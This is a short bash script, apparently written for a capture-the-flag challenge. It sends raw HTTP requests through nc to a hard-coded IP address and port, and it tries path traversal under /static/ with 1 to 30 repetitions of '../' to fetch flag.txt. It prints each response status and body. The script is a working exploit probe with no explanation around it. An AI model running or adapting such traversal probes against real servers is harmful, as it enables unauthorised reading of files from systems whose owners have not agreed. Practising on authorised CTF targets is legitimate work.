#!/bin/bash
# Test extreme path traversal via /static/
for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 20 25 30; do
    path="/static/"
    for j in $(seq 1 $i); do
        path="${path}../"
    done
    path="${path}flag.txt"
    echo -n "Testing $path: "
    resp=$(printf "GET $path HTTP/1.0\r\nHost: x\r\n\r\n" | timeout 10 nc 45.56.66.96 7789 2>/dev/null)
    status=$(echo "$resp" | head -1)
    body=$(echo "$resp" | tail -1)
    echo "$status | $body"
    sleep 1
done
